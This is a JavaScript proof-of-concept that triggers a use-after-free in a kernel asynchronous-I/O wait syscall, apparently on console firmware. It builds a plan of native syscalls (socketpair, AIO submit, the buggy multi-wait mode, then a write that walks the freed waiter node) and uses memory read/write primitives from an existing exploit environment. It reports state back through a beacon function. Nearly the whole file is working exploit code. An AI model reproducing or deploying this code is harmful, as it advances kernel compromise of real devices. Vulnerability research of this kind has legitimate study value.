function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

function poc_notify(request) {
  return poc_call(native_context.targets.notify_fn, [0, request, 0xc30, 0]);
}

// Deterministic 663 aio_multi_wait UAF (13.60 shape): mode=0 count=2 frees
// a waiter node request 0 still references; the completing write walks it.
function poc_run() {
  const FD0 = 5, FD1 = 8;

  const ctx = malloc(0x500);
  const tid_slot = malloc(8);
  const sv = malloc(16);
  const reqsA = malloc(0x50);
  const idsA = malloc(16);
  const reqsB = malloc(0x50);
  const idsB = malloc(16);
  const out = malloc(16);
  const st = malloc(16);
  const errs = malloc(16);
  const tb = malloc(8);
  const wb = malloc(16);
  const ba = malloc(0x100);

  for (let off = 0; off < 0x500; off += 8) write64(ctx + off, 0n);

  const init_req = (base) => {
    write32(base + 0x08, 0x10);
    write64(base + 0x10, ba);
    write32(base + 0x20, FD0);
  };
  init_req(reqsA); init_req(reqsA + 0x28);
  init_req(reqsB); init_req(reqsB + 0x28);

  write64(tb, 2000n);
  for (let i = 0; i < 16; i += 4) write32(wb + i, 0x41424344);

  const plan = [];
  plan.push(poc_syscall(135, [1, 1, 0, sv]));            // socketpair
  plan.push(poc_syscall(669, [0x1001, reqsA, 2, 3, idsA])); // submit A
  plan.push(poc_syscall(663, [idsA, 2, out, 1, tb]));      // control mode 1
  plan.push(poc_syscall(669, [0x1001, reqsB, 2, 3, idsB])); // submit B
  plan.push(poc_syscall(663, [idsB, 2, out + 8, 0, tb]));  // bug shape mode 0
  plan.push(poc_syscall(4, [FD1, wb, 16, 0]));             // complete: UAF walk
  plan.push(poc_syscall(664, [idsB, 2, st]));              // poll states
  plan.push(poc_syscall(662, [idsB, 2, errs]));           // delete B
  plan.push(poc_syscall(662, [idsA, 2, errs + 8]));       // delete A

  setTimeout(() => {
    try {
      const r = [];
      r.push('sv=' + read32(sv) + ',' + read32(sv + 4));
      r.push('idA=0x' + read32(idsA).toString(16) + ',0x' + read32(idsA + 4).toString(16));
      r.push('idB=0x' + read32(idsB).toString(16) + ',0x' + read32(idsB + 4).toString(16));
      r.push('out=0x' + read32(out).toString(16) + ',0x' + read32(out + 4).toString(16) +
        ',0x' + read32(out + 8).toString(16) + ',0x' + read32(out + 12).toString(16));
      r.push('st=0x' + read32(st).toString(16) + ',0x' + read32(st + 4).toString(16));
      r.push('err=0x' + read32(errs).toString(16) + ',0x' + read32(errs + 4).toString(16));
      beacon('AIO', r.join('|'));
      flush_beacons();
    } catch (e) {
      beacon('AIO_ERR', String(e));
      flush_beacons();
    }
  }, 2500);

  return plan;
}
